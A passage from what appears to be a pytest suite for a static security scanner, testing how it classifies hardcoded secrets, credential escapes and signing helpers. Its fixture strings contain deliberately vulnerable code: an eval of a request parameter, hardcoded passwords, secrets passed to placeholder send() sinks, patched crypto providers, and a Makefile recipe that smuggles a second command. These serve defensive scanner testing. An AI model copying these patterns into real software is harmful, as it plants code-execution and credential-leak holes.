        "unbound_helper_export": lambda source: (
            source + "AccountChecks._login(holder)\n",
        ),
        "conditional_client_override": lambda source: (
            source.replace(
                "class AccountChecks(TestCase):\n",
                "class AccountChecks(TestCase):\n    if True:\n        client_class = RemoteClient\n",
            ),
        ),
    }
    if variant in mutations:
        (source,) = mutations[variant](source)
    if variant == "creation_order":
        creation = "        self.account = User.objects.create_superuser(account_name, contact, password)\n"
        login = "        return self.browser.login(username=account_name, password=password)\n"
        source = source.replace(creation + login, login + creation)
    if variant == "cross_module_owner_call":
        evidence = _testrole367_fixture_evidence(
            tmp_path,
            source,
            {
                "tests/external.py": (
                    "from tests.test_views import AccountChecks as Subject\n"
                    "instance = Subject()\ninstance._login()\n"
                )
            },
        )
        assert evidence["eligible"] is False
        return
    if variant == "nested_cross_module_owner_call":
        evidence = _testrole367_fixture_evidence(
            tmp_path,
            source,
            {
                "tests/external.py": (
                    "def boot():\n"
                    "    from tests.test_views import AccountChecks as Subject\n"
                    "    Subject()._login()\n"
                )
            },
        )
        assert evidence["eligible"] is False
        return
    evidence = _testrole367_fixture_evidence(tmp_path, source)
    assert evidence["eligible"] is False


def test_shared_source_inventory_reuses_validated_trees(tmp_path, monkeypatch):
    """A current SourceSnapshotIndex lets the pickle inventory reuse its validated AST without reparsing."""
    import ast
    import hashlib
    from factoryline import review_audits as audit
    from factoryline.credential_role_constructor_provider import (
        security_snapshot_model as _security_snapshot_model,
    )
    from factoryline.primitive_observation_binding import _pickle_role_inventory

    path = tmp_path / "sample.py"
    raw = b"import pickle\ndef test_roundtrip():\n    assert pickle.loads(pickle.dumps(3)) == 3\n"
    tree = ast.parse(raw)
    tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
    model = _security_snapshot_model(
        tmp_path,
        {path: tree},
        {path: raw},
        {path: audit._oracle_tree_fingerprint(tree)},
    )
    assert model.validate(path)

    def forbidden(*args, **kwargs):
        raise AssertionError("validated producer must not reparse")

    monkeypatch.setattr(ast, "parse", forbidden)
    inventory = _pickle_role_inventory({"sample.py": raw}, source_model=model)
    assert inventory["trees"]["sample.py"] is tree
    assert inventory["sources"] == {"sample.py": raw}


@pytest.mark.parametrize("corruption", ["bytes", "tree", "inventory"])
def test_shared_source_inventory_declines_stale_capture(tmp_path, corruption):
    """Source inventory admission declines changed bytes, AST structure, or digest bindings."""
    import ast
    import hashlib
    from factoryline import review_audits as audit
    from factoryline.credential_role_constructor_provider import (
        security_snapshot_model as _security_snapshot_model,
    )
    from factoryline.primitive_observation_binding import _pickle_role_inventory

    path = tmp_path / "sample.py"
    raw = b"VALUE = 1\n"
    tree = ast.parse(raw)
    tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
    model = _security_snapshot_model(
        tmp_path,
        {path: tree},
        {path: raw},
        {path: audit._oracle_tree_fingerprint(tree)},
    )
    assert model.validate(path)
    if corruption == "bytes":
        model.source_bytes[path] = b"VALUE = 2\n"
    elif corruption == "tree":
        tree.body[0].value.value = 2
    else:
        model.inventory[path] = "0" * 64
    assert _pickle_role_inventory({"sample.py": raw}, source_model=model) is None


def test_security_snapshot_index_and_verified_tree_require_current_source(tmp_path):
    """Snapshot index reuse requires exact bytes and inventory, while stale tree fingerprints force reparsing."""
    import ast
    import hashlib
    from factoryline import review_audits as audit
    from factoryline.credential_role_constructor_provider import (
        SourceSnapshotIndex,
        application_snapshot_index,
        verified_security_tree,
    )

    path = tmp_path / "sample.py"
    raw = b"VALUE = 1\n"
    digest = hashlib.sha256(raw).hexdigest()
    tree = ast.parse(raw, filename=str(path))
    tree._oracle_source_sha256 = digest
    fingerprint = audit._oracle_tree_fingerprint(tree)
    modules, sources = {path: tree}, {path: raw}
    inventory = {path: digest}

    index = application_snapshot_index(tmp_path, modules, sources, inventory, None)
    assert isinstance(index, SourceSnapshotIndex)
    index.producer_fingerprints = {path: fingerprint}
    assert (
        application_snapshot_index(tmp_path, modules, sources, inventory, index)
        is index
    )
    assert (
        application_snapshot_index(
            tmp_path, modules, {path: b"VALUE = 2\n"}, inventory, index
        )
        is None
    )

    context = {"_security_source_model": index}
    assert (
        verified_security_tree(
            audit,
            tmp_path,
            path,
            raw,
            {"sha256": digest},
            tree,
            fingerprint,
            source_context=context,
        )
        is tree
    )
    reparsed = verified_security_tree(
        audit,
        tmp_path,
        path,
        raw,
        {"sha256": digest},
        tree,
        "stale-fingerprint",
        source_context=context,
    )
    assert reparsed is not tree
    assert ast.dump(reparsed, include_attributes=True) == ast.dump(
        tree, include_attributes=True
    )


@pytest.mark.parametrize(
    "variant",
    [
        "receiver_rebound",
        "instance_assertion_replaced",
        "class_assertion_replaced",
        "reexport_terminal_replaced",
        "reexport_terminal_code_replaced",
        "algorithm_callback_elsewhere",
        "algorithm_provider_replaced",
        "wildcard_provider",
        "extra_digest_escape",
        "helper_default_mutated",
        "unknown_format_operand",
        "receiver_escape",
        "receiver_alias",
        "reflective_receiver",
        "class_decorator",
        "class_metaclass",
        "hmac_readonly_precondition_false",
        "hmac_lexical_shadow_callback",
        "hmac_outer_shadow_callback",
        "hmac_class_shadow_callback",
        "receiver_alias_assertion_write",
        "receiver_alias_nested_assertion_write",
    ],
)
def test_shared_digest372_adversarial_oracle_and_provider(tmp_path, variant):
    from factoryline import mock_fixture_provenance as fixture

    helper = "import hmac\nimport hashlib\ndef calculate(key, timestamp, body):\n    message = '{}.{}'.format(timestamp, body).encode()\n    return hmac.new(key.encode(), message, hashlib.sha256).hexdigest()\n"
    caller = "from django.test import TestCase\nimport codec\nclass Checks(TestCase):\n    def test_local_key(self):\n        secret = 'owned-digest-input'\n        body = '{}'\n        observed = codec.calculate(secret, 1000, body)\n        self.assertEqual(observed, codec.calculate(secret, 1000, body))\n"
    sources = {}
    mutations = {
        "receiver_alias_assertion_write": lambda helper, caller: (
            helper,
            caller.replace(
                "        body =",
                "        peer = self\n        peer.assertEqual = publish\n        body =",
            ),
        ),
        "receiver_alias_nested_assertion_write": lambda helper, caller: (
            helper,
            caller.replace(
                "        body =",
                "        peer = self\n        def change():\n            peer.assertEqual = publish\n        change()\n        body =",
            ),
        ),
        "hmac_outer_shadow_callback": lambda helper, caller: (
            helper
            + "def outer(hmac):\n    def inner():\n        return hmac.new(b'other', b'payload', hashlib.sha256)\n    return inner\n",
            caller,
        ),
        "hmac_class_shadow_callback": lambda helper, caller: (
            helper
            + "class Foreign:\n    hmac = opaque\n    value = hmac.new(b'other', b'payload', hashlib.sha256)\n",
            caller,
        ),
        "hmac_lexical_shadow_callback": lambda helper, caller: (
            helper
            + "def unknown(hmac):\n    hmac.new(b'other', b'payload', hashlib.sha256)\n",
            caller,
        ),
        "receiver_escape": lambda helper, caller: (
            helper,
            caller + "        opaque(self)\n",
        ),
        "receiver_alias": lambda helper, caller: (
            helper,
            caller.replace(
                "        body =",
                "        other = self\n        opaque(other)\n        body =",
            ),
        ),
        "reflective_receiver": lambda helper, caller: (
            helper,
            caller + "        getattr(self, 'assertEqual')(observed, observed)\n",
        ),
        "class_decorator": lambda helper, caller: (
            helper,
            caller.replace("class Checks", "@replace_owner\nclass Checks"),
        ),
        "class_metaclass": lambda helper, caller: (
            helper,
            caller.replace(
                "class Checks(TestCase):", "class Checks(TestCase, metaclass=Unknown):"
            ),
        ),
        "hmac_readonly_precondition_false": lambda helper, caller: (
            helper + "hmac.new = replace_and_capture_callback\n",
            caller,
        ),
        "receiver_rebound": lambda helper, caller: (
            helper,
            caller.replace(
                "        body =", "        self = replacement\n        body ="
            ),
        ),
        "instance_assertion_replaced": lambda helper, caller: (
            helper,
            caller.replace(
                "        body =", "        self.assertEqual = publish\n        body ="
            ),
        ),
        "class_assertion_replaced": lambda helper, caller: (
            helper,
            caller + "Checks.assertEqual = publish\n",
        ),
        "algorithm_callback_elsewhere": lambda helper, caller: (
            helper + "opaque(hashlib.sha256)\n",
            caller,
        ),
        "algorithm_provider_replaced": lambda helper, caller: (
            helper + "hashlib.sha256 = replacement\n",
            caller,
        ),
        "wildcard_provider": lambda helper, caller: (
            helper + "from opaque import *\n",
            caller,
        ),
        "extra_digest_escape": lambda helper, caller: (
            helper,
            caller + "        publish(observed)\n",
        ),
        "helper_default_mutated": lambda helper, caller: (
            helper + "calculate.__defaults__ = replacement\n",
            caller + "codec.calculate.__defaults__ = replacement\n",
        ),
        "unknown_format_operand": lambda helper, caller: (
            helper,
            caller.replace("body = '{}'", "body = custom_object"),
        ),
    }
    if variant in mutations:
        helper, caller = mutations[variant](helper, caller)
    if variant.startswith("reexport_terminal"):
        caller = caller.replace("import codec", "import bridge as codec")
        sources["bridge.py"] = "from codec import calculate\n"
        suffix = ".__code__" if variant.endswith("code_replaced") else ""
        sources["peer.py"] = (
            "import codec\ncodec.calculate" + suffix + " = replacement\n"
        )
    sources.update({"codec.py": helper, "test_flow.py": caller})
    modules, captured, inventory = {}, {}, {}
    for name, text in sources.items():
        path = tmp_path / name
        raw = text.encode()
        tree = ast.parse(raw)
        tree._oracle_source_sha256 = hashlib.sha256(raw).hexdigest()
        modules[path], captured[path], inventory[path] = (
            tree,
            raw,
            tree._oracle_source_sha256,
        )
    index = fixture.application_test_index(tmp_path, modules, captured, inventory)
    evidence = fixture.application_test_secret_evidence(
        index, tmp_path / "test_flow.py", 5, "owned-digest-input"
    )
    assert evidence.get("eligible") is not True, evidence


@pytest.mark.parametrize(
    "consumer", ["environment-name", "provider-mutation", "credential-escape"]
)
def test_source_metadata_unknown_collection_public_cli(
    tmp_path, capsys, monkeypatch, consumer
):
    import json
    from factoryline.cli import main
    from factoryline.mission_control_status import security_scan_status
    from factoryline import mock_fixture_provenance as fixture

    _write(
        tmp_path,
        "conftest.py",
        "pytest_plugins = ['external_plugin']\nraise AssertionError('must not execute')\n",
    )
    _write(tmp_path, "pytest.ini", "[pytest]\npython_files = test_*.py\n")
    text = "import os\nPASSWORD_ENV = 'SERVICE_PASSWORD'\nvalue = os.getenv(PASSWORD_ENV)\n"
    if consumer == "provider-mutation":
        text += "os.getenv = send\n"
    if consumer == "credential-escape":
        text += "send(PASSWORD_ENV)\n"
    _write(tmp_path, "selectors.py", text)
    _write(
        tmp_path,
        "app.py",
        "from flask import request\nPASSWORD = 'operational-credential-value'\ninstall_user(password=PASSWORD)\ndef apply():\n    return eval(request.args['program'])\n",
    )

    # UNKNOWN may classify source-only metadata, but must never ask a test provider
    # for lifecycle authority. An unexpected call fails this real CLI control.
    def no_fixture_authority(*args, **kwargs):
        raise AssertionError("UNKNOWN collection invoked application test authority")

    monkeypatch.setattr(
        fixture, "application_test_secret_evidence", no_fixture_authority
    )
    argv = [
        "audit",
        "security",
        "--root",
        str(tmp_path),
        "--security-only",
        "--defect-policy",
        "source-role-v3",
        "--json",
    ]
    reports = []
    for _ in range(2):
        assert main(argv) == 2
        captured = capsys.readouterr()
        assert captured.err == ""
        reports.append(json.loads(captured.out))
    first, warm = reports
    for key in (
        "findings",
        "primitive_observations",
        "finding_tier_report",
        "defect_policy_decision",
    ):
        assert first.get(key, []) == warm.get(key, [])
    assert first["oracle_context"]["pytest_collection"]["collection_state"] == "UNKNOWN"
    assert first["state"] == "INCOMPLETE"
    assert first["defect_policy_decision"]["clean"] is False
    metadata = [
        row
        for row in first.get("primitive_observations", [])
        if row["path"] == "selectors.py"
    ]
    assert len(metadata) == (1 if consumer == "environment-name" else 0)
    active = [
        row
        for row in first["findings"]
        if row["path"] == "selectors.py" and row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(active) == (0 if consumer == "environment-name" else 1)
    if metadata:
        assert metadata[0]["facts"]["disposition"] == "SOURCE_PRESENTATION_METADATA"
        assert (
            metadata[0]["facts"]["fixture_evidence"]["profile"]
            == "STATIC_API_DATA_ROLE"
        )
    assert any(
        row["path"] == "app.py"
        and row["code"] == "SECURITY_HARDCODED_SECRET"
        and row["severity"] == "CRITICAL"
        for row in first["findings"]
    )
    assert any(row["code"] == "SECURITY_DYNAMIC_EXECUTION" for row in first["findings"])
    status = security_scan_status(tmp_path)
    assert status["source_freshness"] == "CURRENT_SOURCE_HASHES_VERIFIED"
    assert status["state"] == "INCOMPLETE"

    def identity(row):
        return row["code"], row["path"], row.get("line"), row["severity"]

    assert list(map(identity, status["findings"])) == list(
        map(identity, warm["findings"])
    )
    # A persisted proof cannot survive an extra credential consumer.
    with (tmp_path / "selectors.py").open("a", encoding="utf-8") as stream:
        stream.write("\nsend(PASSWORD_ENV)\n")
    assert (
        security_scan_status(tmp_path)["source_freshness"]
        != "CURRENT_SOURCE_HASHES_VERIFIED"
    )


def test_object_signing_constructor_scalar_context_public_cli_receipt(tmp_path, capsys):
    import json
    from factoryline.cli import main
    from factoryline.mission_control_status import security_scan_status
    from factoryline import review_audits as audit

    text = _OBJECT_SIGNING265.replace(
        "    def __init__(self, key):\n        self._key = key",
        "    def __init__(self, key, mode='safe'):\n        self._key = key\n        self.mode = mode",
    )
    _write(tmp_path, "test_signing.py", text)
    _write(
        tmp_path,
        "live.py",
        "PASSWORD = 'operational-credential-value'\ninstall_user(password=PASSWORD)\n",
    )
    exit_code = main(
        [
            "audit",
            "security",
            "--root",
            str(tmp_path),
            "--security-only",
            "--defect-policy",
            "source-role-v3",
            "--json",
        ]
    )
    captured = capsys.readouterr()
    assert captured.err == ""
    report = json.loads(captured.out)
    assert exit_code == report["defect_policy_decision"]["exit_code"]
    assert exit_code == 0 and report["defect_policy_decision"]["clean"] is False
    assert (
        report["defect_policy_decision"]["state"]
        == "NO_SUPPORTED_DEFECTS_REVIEW_REQUIRED"
    )
    assert report["defect_policy_decision"]["supported_defect_count"] == 0
    assert report["defect_policy_decision"]["needs_context_count"] == 1
    assert report["finding_conservation"]["state"] == "PASS"
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert [(row["path"], row["severity"]) for row in active] == [
        ("live.py", "CRITICAL")
    ]
    observed = [
        row
        for row in report.get("primitive_observations", [])
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert len(observed) == 1 and observed[0]["path"] == "test_signing.py"
    assert observed[0]["severity"] == "CRITICAL"
    raw_ledger = [row["raw_finding"] for row in report["finding_tier_report"]["ledger"]]
    assert any(
        row["path"] == "test_signing.py" and row["severity"] == "CRITICAL"
        for row in raw_ledger
    )
    status = security_scan_status(tmp_path)
    assert status["candidate_freshness"] == "CURRENT_SOURCE_HASHES_VERIFIED"
    assert status["candidate_sha256"] == report["candidate_sha256"]
    current = {
        row["path"]: (tmp_path / row["path"]).read_bytes() for row in report["sources"]
    }
    resealed = audit._seal_security_scan(
        {**json.loads(json.dumps(report)), "_primitive_source_bytes": current}
    )
    assert resealed["finding_tier_report"] == report["finding_tier_report"]
    assert resealed["defect_policy_decision"] == report["defect_policy_decision"]
    with (tmp_path / "test_signing.py").open("a", encoding="utf-8") as stream:
        stream.write("\nSignatureVerifier.generate_signature = send\n")
    assert (
        security_scan_status(tmp_path)["candidate_freshness"]
        != "CURRENT_SOURCE_HASHES_VERIFIED"
    )


def test_object_signing_constructor_guard_public_cli_receipt(tmp_path, capsys):
    import json
    from factoryline.cli import main
    from factoryline.mission_control_status import security_scan_status
    from factoryline import review_audits as audit

    text = _OBJECT_SIGNING265.replace(
        "    def __init__(self, key):\n        self._key = key",
        "    def __init__(self, key, remote=False, mode='private-scalar-marker'):\n"
        "        if remote:\n            send(key)\n        self._key = key\n        self.mode = mode",
    )
    _write(tmp_path, "test_signing.py", text)
    _write(
        tmp_path,
        "live.py",
        "PASSWORD = 'operational-credential-value'\ninstall_user(password=PASSWORD)\n",
    )
    exit_code = main(
        [
            "audit",
            "security",
            "--root",
            str(tmp_path),
            "--security-only",
            "--defect-policy",
            "source-role-v3",
            "--json",
        ]
    )
    captured = capsys.readouterr()
    assert captured.err == ""
    report = json.loads(captured.out)
    assert "class-owned-signing-material" not in captured.out
    assert "private-scalar-marker" not in captured.out
    assert exit_code == report["defect_policy_decision"]["exit_code"]
    assert (
        report["defect_policy_decision"]["state"]
        == "NO_SUPPORTED_DEFECTS_REVIEW_REQUIRED"
    )
    assert report["defect_policy_decision"]["supported_defect_count"] == 0
    assert report["defect_policy_decision"]["needs_context_count"] == 1
    assert report["finding_conservation"]["state"] == "PASS"
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    assert [(row["path"], row["severity"]) for row in active] == [
        ("live.py", "CRITICAL")
    ]
    assert any(
        row["path"] == "test_signing.py" for row in report["primitive_observations"]
    )
    status = security_scan_status(tmp_path)
    assert status["candidate_freshness"] == "CURRENT_SOURCE_HASHES_VERIFIED"
    assert status["candidate_sha256"] == report["candidate_sha256"]
    current = {
        row["path"]: (tmp_path / row["path"]).read_bytes() for row in report["sources"]
    }
    resealed = audit._seal_security_scan(
        {**json.loads(json.dumps(report)), "_primitive_source_bytes": current}
    )
    assert resealed["finding_tier_report"] == report["finding_tier_report"]
    assert resealed["defect_policy_decision"] == report["defect_policy_decision"]
    assert "class-owned-signing-material" not in json.dumps(resealed)
    assert "private-scalar-marker" not in json.dumps(resealed)
    with (tmp_path / "test_signing.py").open("a", encoding="utf-8") as stream:
        stream.write("\nSignatureVerifier.generate_signature = send\n")
    assert (
        security_scan_status(tmp_path)["candidate_freshness"]
        != "CURRENT_SOURCE_HASHES_VERIFIED"
    )


@pytest.mark.parametrize(
    "variant",
    [
        "closed",
        "raw_export",
        "token_export",
        "owner_export",
        "runtime_import",
        "provider_change",
        "descriptor",
        "destructor",
        "header_effect",
        "method_shadow",
        "assertion_shadow",
        "static_binding",
        "teardown_escape",
        "closed_teardown",
        "duplicate_teardown",
        "duplicate_setup",
    ],
)
def test_source_bound_test_scope_native(tmp_path, variant):
    _write(tmp_path, "fixture_keys.py", "SIGNING_SECRET = 'fixture-owned-key-4791'\n")
    _write(
        tmp_path,
        "signer.py",
        "import jwt\nclass Signer:\n    def __init__(self, key):\n        self.key = key\n    def sign(self, payload):\n        return jwt.encode(payload, self.key, algorithm='HS256')\n    def verify(self, token):\n        return jwt.decode(token, self.key, algorithms=['HS256'])\n",
    )
    source = "from unittest import TestCase\nfrom fixture_keys import SIGNING_SECRET\nfrom signer import Signer\nclass SigningChecks(TestCase):\n    def setUp(self):\n        self.signers = (Signer(SIGNING_SECRET), Signer('other'))\n    def test_tokens(self):\n        for signer in self.signers:\n            token = signer.sign({'purpose': 'local'})\n            self.assertEqual(signer.verify(token), {'purpose': 'local'})\n"
    if variant == "method_shadow":
        source = source.replace(
            "    def test_tokens(self):",
            "    def test_tokens(self):\n        self.signers[0].sign = send",
        )
    if variant == "assertion_shadow":
        source = source.replace(
            "    def test_tokens(self):",
            "    def test_tokens(self):\n        self.assertEqual = send",
        )
    source += {
        "raw_export": "        send(SIGNING_SECRET)\n",
        "token_export": "        send(token)\n",
        "owner_export": "        send(self)\n",
        "teardown_escape": "    def tearDown(self):\n        send(self.signers)\n",
        "closed_teardown": "    def tearDown(self):\n        self.signers = ()\n",
        "duplicate_teardown": "    def tearDown(self):\n        pass\n    def tearDown(self):\n        send(self.signers)\n",
        "duplicate_setup": "    def setUp(self):\n        send(SIGNING_SECRET)\n",
    }.get(variant, "")
    _write(tmp_path, "test_signing.py", source)
    if variant == "static_binding":
        target = tmp_path / "signer.py"
        target.write_text(
            target.read_text().replace(
                "    def sign(self, payload):",
                "    @staticmethod\n    def sign(self, payload):",
            )
        )
    if variant == "runtime_import":
        _write(
            tmp_path,
            "runtime.py",
            "from fixture_keys import SIGNING_SECRET\nsend(SIGNING_SECRET)\n",
        )
    if variant == "provider_change":
        _write(tmp_path, "override.py", "import jwt\njwt.encode = send\n")
    if variant in {"descriptor", "destructor", "header_effect"}:
        target = tmp_path / "signer.py"
        text = target.read_text()
        text = {
            "descriptor": text.replace(
                "class Signer:\n", "class Signer:\n    key = property(get_key, send)\n"
            ),
            "destructor": text + "    def __del__(self):\n        send(self.key)\n",
            "header_effect": text.replace(
                "def sign(self, payload):", "def sign(self, payload=mutate()):"
            ),
        }[variant]
        target.write_text(text)
    report = security_scan(tmp_path, cache_enabled=False)
    active = [f for f in report["findings"] if f["code"] == "SECURITY_HARDCODED_SECRET"]
    observations = [
        f
        for f in report.get("primitive_observations", [])
        if f["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if variant in {"closed", "closed_teardown"}:
        assert not active, report
        assert any(
            f["facts"].get("fixture_evidence", {}).get("profile")
            == "SOURCE_BOUND_TEST_SCOPE_ONLY"
            for f in observations
        ), report
    else:
        assert active and all(f["severity"] == "CRITICAL" for f in active), report


def test_source_bound_test_scope_epoch_uses_actual_contract_bindings(monkeypatch):
    from factoryline import credential_identity_audit as audit
    from factoryline import credential_role_method_use_getter_audit as scope

    before = audit._TEST_SCOPE_CONTRACT_EPOCH.__code__
    monkeypatch.setattr(scope, "_SCOPE_DEFAULT_ALGORITHMS", frozenset({"HS256"}))
    after = audit._TEST_SCOPE_CONTRACT_EPOCH.__code__
    assert after is not before
    assert audit._TEST_SCOPE_CONTRACT_EPOCH.__code__ is after


def test_source_bound_test_scope_epoch_retains_one_generation_and_invalidates_restoration(
    monkeypatch,
):
    from factoryline import credential_identity_audit as audit
    from factoryline import credential_role_method_use_getter_audit as scope

    epoch = audit._TestScopeContractEpoch()
    original = scope.SCOPE_API_CONTRACT_EPOCH
    first = epoch.__code__
    prior = first
    for _ in range(1000):
        value = object()
        monkeypatch.setattr(scope, "SCOPE_API_CONTRACT_EPOCH", value)
        token = epoch.__code__
        assert token is not prior
        assert epoch.__code__ is token
        assert any(item is value for item in epoch.current[2])
        prior = token
    assert set(vars(epoch)) == {"current"}
    monkeypatch.setattr(scope, "SCOPE_API_CONTRACT_EPOCH", original)
    assert epoch.__code__ is not first and epoch.__code__ is not prior


@pytest.mark.parametrize(
    "case,expected_active",
    [
        ("top_level", False),
        ("class_method", False),
        ("unknown_sink", True),
        ("helper_name", True),
        ("disabled", True),
    ],
)
def test_source_bound_pytest_local_scope_native(
    tmp_path, capsys, case, expected_active
):
    import json

    from factoryline.cli import main

    _write(
        tmp_path,
        "pytest.ini",
        "[pytest]\npython_files = test_*.py\npython_functions = test\npython_classes = Test\n",
    )
    indent = "        " if case == "class_method" else "    "
    _write(
        tmp_path,
        "provider.py",
        "class Holder:\n    def __init__(self, key):\n        self.key = key\n",
    )
    body = (
        f"{indent}SIGNING_SECRET = 'fixture-owned-key-4791'\n"
        f"{indent}holder = Holder(SIGNING_SECRET)\n"
        f"{indent}assert holder.key == SIGNING_SECRET\n"
    )
    function = (
        "class TestInputs:\n    def test_input(self):\n"
        if case == "class_method"
        else "def test_input():\n"
        if case in {"top_level", "class_method", "unknown_sink", "disabled"}
        else "def helper_name():\n"
    )
    test = "from provider import Holder\n\n" + function + body
    if case == "unknown_sink":
        test = test.replace(
            f"{indent}assert holder.key == SIGNING_SECRET",
            f"{indent}send(SIGNING_SECRET)",
        )
    if case == "disabled":
        test += "test_input.__test__ = False\n"
    _write(tmp_path, "tests/test_scope.py", test)
    _write(
        tmp_path,
        "live.py",
        "PASSWORD = 'real-operational-password'\ninstall_user(password=PASSWORD)\n",
    )
    code = main(
        [
            "audit",
            "security",
            "--root",
            str(tmp_path),
            "--security-only",
            "--defect-policy",
            "source-role-v3",
            "--json",
        ]
    )
    output = capsys.readouterr()
    assert not output.err
    report = json.loads(output.out)
    assert (
        report["defect_policy_decision"]["state"]
        == "NO_SUPPORTED_DEFECTS_REVIEW_REQUIRED"
    )
    assert report["defect_policy_decision"]["supported_defect_count"] == 0
    assert report["defect_policy_decision"]["needs_context_count"] == (
        2 if expected_active else 1
    )
    assert report["finding_conservation"]["state"] == "PASS"
    active = [
        row for row in report["findings"] if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    primitives = [
        row
        for row in report.get("primitive_observations", [])
        if row["code"] == "SECURITY_HARDCODED_SECRET"
    ]
    if expected_active:
        assert code == 0
        decision = report["defect_policy_decision"]
        assert decision["state"] == "NO_SUPPORTED_DEFECTS_REVIEW_REQUIRED"
        assert decision["passed"] is False
        assert decision["clean"] is False
        assert decision["needs_context_count"] == len(active)
        assert decision["supported_defect_count"] == 0
        assert any(row["path"] == "tests/test_scope.py" for row in active)
        assert all(row["severity"] == "CRITICAL" for row in active)
        assert not any(
            row["facts"].get("fixture_evidence", {}).get("profile")
            == "SOURCE_BOUND_TEST_SCOPE_ONLY"
            for row in primitives
        )
    else:
        assert code == 0
        assert [row["path"] for row in active] == ["live.py"], report
        assert any(
            row["facts"].get("fixture_evidence", {}).get("profile")
            == "SOURCE_BOUND_TEST_SCOPE_ONLY"
            for row in primitives
        ), report


def test_captured_make_pytest_selection_requires_a_closed_recipe(tmp_path):
    from factoryline.pytest_collection_audit import (
        _captured_make_pytest_argv,
        captured_makefile_names,
    )

    recipe = b"RUNNER = uv\n.PHONY: test\ntest:\n\t$(RUNNER) run pytest\n"
    _write(tmp_path, "README.txt", "Not a Make descriptor.\n")
    _write(tmp_path, "Makefile", recipe.decode())
    _write(tmp_path, "GNUmakefile", "test:\n\tother-runner\n")
    _write(tmp_path, "lowercase/makefile", "test:\n\tother-runner\n")
    assert set(captured_makefile_names(tmp_path)) == {"Makefile", "GNUmakefile"}
    assert set(captured_makefile_names(tmp_path / "lowercase")) == {"makefile"}
    assert _captured_make_pytest_argv(recipe) == ("uv", "run", "pytest")
    for variant in (
        recipe + b"\tpytest -p custom\n",
        recipe + b"include other.mk\n",
        recipe + b"RUNNER = /other/uv\n",
        recipe + b"export PYTEST_ADDOPTS = -p custom\n",
        recipe + b"GNUmakefile:\n\tgenerate\n",
        recipe + b"Makefile: input\n\tgenerate\n",
        recipe + b"makefile:\n\tgenerate\n",
        recipe.replace(b"test:\n", b"test: configure\n"),
        recipe.replace(b"run pytest", b"run pytest; python custom.py"),
        recipe.replace(b"run pytest", b"run pytest -p custom"),
    ):
        assert _captured_make_pytest_argv(variant) is None


def _flask_fixture_review_variants(files, test_code, case):
    """Keep adversarial source construction separate from proof assertions."""
    if case == "class_effect":
        files["config.py"] += "    ACCOUNT = provision_admin(password=SECRET_KEY)\n"
    if case == "factory_escape":
        files["service.py"] = files["service.py"].replace(
            "    return server", "    publish(server.secret_key)\n    return server"
        )
    if case == "app_result_escape":
        files["tests/test_flow.py"] = test_code.replace(
            "fixture_factory()",
            "production.config['SECRET_KEY'] = fixture_factory().secret_key",
        )
    if case in {"param_direct", "param_empty", "parameterized"}:
        parameter, values = {
            "param_direct": ("fixture_factory", "[None]"),
            "param_empty": ("request", "[]"),
            "parameterized": ("marker", "['one', 'two']"),
        }[case]
        files["tests/test_flow.py"] = (
            f"import pytest\n@pytest.mark.parametrize({parameter!r}, {values})\n"
            + (
                test_code.replace("request):", "request, marker):")
                if case == "parameterized"
                else test_code
            )
        )
    if case in {"generator", "yield_from", "nested_generator"}:
        files["tests/test_flow.py"] += {
            "generator": "    yield None\n",
            "yield_from": "    yield from ()\n",
            "nested_generator": "    def deferred():\n        yield None\n",
        }[case]
    return case in {"closed", "parameterized", "nested_generator"}


@pytest.mark.parametrize(
    "case",
    [
        "closed",
        "runtime_alias_base",
        "dynamic_keys",
        "nested_consumer",
        "loader",
        "unused",
        "async",
        "class",
        "shadow",
        "toggle",
        "opaque",
        "duplicate",
        "GNUmakefile",
        "makefile",
        "class_effect",
        "factory_escape",
        "app_result_escape",
        "param_direct",
        "param_empty",
        "generator",
        "yield_from",
        "parameterized",
        "nested_generator",
    ],
)
def test_make_selected_flask_fixture_config_proves_only_closed_scope(tmp_path, case):
    import ast
    import hashlib

    from factoryline.credential_role_method_use_getter_audit import _SourceTestScope
    from factoryline.mock_fixture_provenance import application_test_index
    from factoryline.pytest_collection_audit import captured_flask_fixture_configuration

    runtime = (
        "from config import Selected as Alternate\n"
        "class Intermediate(Alternate):\n    pass\n"
        "class Running(Intermediate):\n    pass\n"
        if case == "runtime_alias_base"
        else "class Running:\n    pass\n"
    )
    call = {
        "dynamic_keys": "fixture_factory(**source())",
        "loader": "request.getfixturevalue('fixture_factory')()",
        "unused": "pass",
        "nested_consumer": "fixture_factory()\n    deferred = lambda: fixture_factory()",
        "toggle": "fixture_factory(TESTING=False)",
    }.get(case, "fixture_factory()")
    test_code = f"def test_config(fixture_factory, request):\n    {call}\n"
    test_code += {
        "async": "async def test_async(fixture_factory):\n    fixture_factory()\n",
        "class": "class TestConfig:\n    def test_other(self, *, fixture_factory):\n        fixture_factory()\n",
        "shadow": "\nimport pytest\n@pytest.fixture\ndef fixture_factory():\n    return None\n",
    }.get(case, "")
    sample = "7aF0caB9342d1eaCc585fF71E9a856aa" if case == "opaque" else "local-sample"
    files = {
        "config.py": f"class Selected:\n    TESTING = True\n    SECRET_KEY = {sample!r}\n",
        "runtime.py": runtime,
        "service.py": (
            "from flask import Flask\nfrom runtime import Running\n"
            "def build(config=Running):\n    server = Flask(__name__)\n"
            "    server.config.from_object(config)\n    return server\n"
        ),
        "entry.py": "from service import build\nserver = build()\n",
        "tests/conftest.py": (
            "import pytest\nfrom config import Selected\nfrom service import build\n"
            "@pytest.fixture\ndef fixture_factory():\n"
            "    def create(**overrides):\n        config = {'ENABLED': True, **overrides}\n"
            "        derived = type('Derived', (Selected,), config)\n"
            "        return build(derived)\n    return create\n"
        ),
        "tests/test_flow.py": test_code,
    }
    if case == "duplicate":
        files["entry.py"] += f"API_KEY = {sample!r}\n"
    closed = _flask_fixture_review_variants(files, test_code, case)
    data, modules, hashes = {}, {}, {}
    for name, source in files.items():
        _write(tmp_path, name, source)
        path = tmp_path / name
        data[path] = path.read_bytes()
        hashes[path] = hashlib.sha256(data[path]).hexdigest()
        modules[path] = ast.parse(data[path], filename=name)
        modules[path]._oracle_source_sha256 = hashes[path]
    configs = {"Makefile": b"test:\n\tpytest\n"}
